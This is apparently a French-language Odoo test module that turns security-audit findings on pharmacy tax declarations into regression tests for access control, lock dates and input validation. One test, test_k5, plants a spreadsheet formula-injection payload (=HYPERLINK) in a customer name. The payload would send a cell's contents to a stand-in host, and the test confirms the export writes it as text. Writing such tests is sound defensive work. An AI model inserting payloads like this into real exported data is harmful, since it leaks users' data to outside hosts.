"""Troisième audit de sécurité (lot 20, D101) : une attaque par test contre les déclarations fiscales (constats K1 à
K8 de docs/pharmacy/AUDIT_SECURITE.md)."""
import io
import zipfile
from datetime import date

from dateutil.relativedelta import relativedelta

from odoo import fields
from odoo.exceptions import AccessError, UserError, ValidationError
from odoo.tests import new_test_user, tagged

from .test_declarations import MOIS, DeclarationsCase


@tagged("post_install", "-at_install", "chantrea")
class TestAuditLot20Declarations(DeclarationsCase):

    @classmethod
    def setUpClass(cls):
        super().setUpClass()
        cls.autre_branche = cls.env["res.company"].create({"name": "Autre branche (test lot 20)",
                                                           "parent_id": cls.mere.id,
                                                           "country_id": cls.env.ref("base.kh").id})
        toutes = cls.env["res.company"].search([("id", "child_of", cls.mere.id)])
        cls.comptable = new_test_user(cls.env, login="comptable_lot20", groups="account.group_account_manager",
                                      company_id=cls.mere.id, company_ids=toutes.ids)
        # Comptable d'une seule branche : il voit la société mère (règle d'Odoo), pas les autres branches.
        cls.comptable_branche = new_test_user(cls.env, login="comptable_branche_lot20",
                                              groups="account.group_account_manager", company_id=cls.branche.id,
                                              company_ids=(cls.mere | cls.branche).ids)

    def calculee(self, utilisateur=None):
        self.ventes_du_mois()
        declaration = self.env["chantrea.declaration.fiscale"].create({"type": "t7001", "mois": MOIS})
        declaration.action_calculer()
        return declaration.with_user(utilisateur or self.comptable).with_context(
            allowed_company_ids=(utilisateur or self.comptable).company_ids.ids)

    def test_k1_cases_en_lecture_seule(self):
        """Les cases d'une déclaration validée réécrites (TVA à payer à zéro), effacées ou ajoutées."""
        declaration = self.calculee()
        ligne = declaration.ligne_ids[:1]
        with self.assertRaises(AccessError):
            ligne.write({"taxe_khr": 0, "montant_khr": 0})
        with self.assertRaises(AccessError):
            ligne.unlink()
        with self.assertRaises(AccessError):
            self.env["chantrea.declaration.ligne"].with_user(self.comptable).create(
                {"declaration_id": declaration.id, "code": "FAUX", "taxe_khr": 1})

    def test_k2_etat_et_chiffres_par_les_boutons(self):
        """Une déclaration « validée » à la main, jamais calculée, au nom d'un autre."""
        Declaration = self.env["chantrea.declaration.fiscale"].with_user(self.comptable)
        with self.assertRaises(AccessError):
            Declaration.create({"type": "t7001", "mois": MOIS, "state": "done", "valide_par_id": 2})
        declaration = self.calculee()
        for valeurs in ({"state": "done"}, {"valide_par_id": 2}, {"chiffre_affaires_khr": 1},
                        {"company_id": self.branche.id}):
            with self.assertRaises(AccessError):
                declaration.write(valeurs)
        declaration.write({"acompte_khr": 1000, "note": "corrigé"})  # cases saisies : permises

    def test_k3_mois_en_cours_jamais_verrouille(self):
        """Une déclaration d'un mois à venir validée : taxes de toutes les pharmacies verrouillées jusqu'à 2099."""
        mois = fields.Date.context_today(self.env.user).replace(day=1)
        for debut in (mois, date(2099, 12, 1)):
            declaration = self.env["chantrea.declaration.fiscale"].create({"type": "wt003", "mois": debut})
            with self.assertRaises(UserError):
                declaration.with_user(self.comptable).action_valider()
        self.assertFalse(self.mere.tax_lock_date and self.mere.tax_lock_date >= mois)

    def test_k3_branche_seule_ne_valide_pas_et_brouillon_deverrouille(self):
        """Un comptable d'une branche verrouille le mois de toute la société ; la remise en brouillon le rouvre."""
        declaration = self.calculee()
        with self.assertRaises(AccessError):
            declaration.with_user(self.comptable_branche).with_context(
                allowed_company_ids=(self.mere | self.branche).ids).action_valider()
        verrou_avant = self.mere.tax_lock_date
        declaration.action_valider()
        fin = MOIS + relativedelta(months=1, days=-1)
        self.assertEqual(self.mere.tax_lock_date, max(fin, verrou_avant or fin))
        declaration.action_brouillon()
        if not verrou_avant or verrou_avant < fin:
            self.assertFalse(self.mere.tax_lock_date and self.mere.tax_lock_date >= fin, "mois rouvert")

    def test_k4_k7_chiffres_des_autres_branches(self):
        """Un comptable d'une branche lit l'annexe des autres, sort les livres de toutes, ouvre le détail d'une case."""
        declaration = self.calculee().with_user(self.comptable_branche).with_context(
            allowed_company_ids=(self.mere | self.branche).ids)
        for action in (declaration.action_calculer, declaration.action_livres, declaration.action_imprimer,
                       declaration.ligne_ids.filtered(lambda l: l.code == "KH_T7001_3_2_2_1A").action_detail):
            with self.assertRaises(AccessError):
                action()
        branches_vues = declaration.annexe_ids.branche_id
        self.assertTrue(branches_vues <= (self.mere | self.branche))

    def test_k5_pas_de_formule_dans_les_livres(self):
        """Un nom de client « =HYPERLINK(…) » devenu formule dans le classeur du comptable."""
        self.assujetti.name = '=HYPERLINK("https://x.example/?"&D5,"Clinique")'
        declaration = self.calculee()
        with zipfile.ZipFile(io.BytesIO(declaration._fichier_livres())) as classeur:
            feuilles = "".join(classeur.read(n).decode() for n in classeur.namelist() if "worksheets/sheet" in n)
            textes = classeur.read("xl/sharedStrings.xml").decode()
        self.assertNotIn("HYPERLINK", feuilles, "le nom n'est pas une formule")
        self.assertIn("HYPERLINK", textes, "le nom est écrit comme du texte")

    def test_k6_taux_d_une_piece_validee_fige(self):
        """Le taux USD/KHR d'une facture validée changé pour gonfler la TVA déductible en riels."""
        facture = self.facture(self.assujetti, 100.0, self.tva_vente)
        facturiere = new_test_user(self.env, login="facturiere_lot20", groups="account.group_account_invoice")
        with self.assertRaises(UserError):
            facture.with_user(facturiere).write({"chantrea_taux_khr": 1})
        self.assertTrue(facture.chantrea_taux_khr > 1)

    def test_k8_montants_saisis_positifs(self):
        declaration = self.calculee()
        for valeurs in ({"acompte_khr": -1}, {"credit_precedent_khr": -5}, {"autres_taxes_khr": -1},
                        {"acompte_taux": 150}):
            with self.assertRaises(ValidationError):
                declaration.write(valeurs)
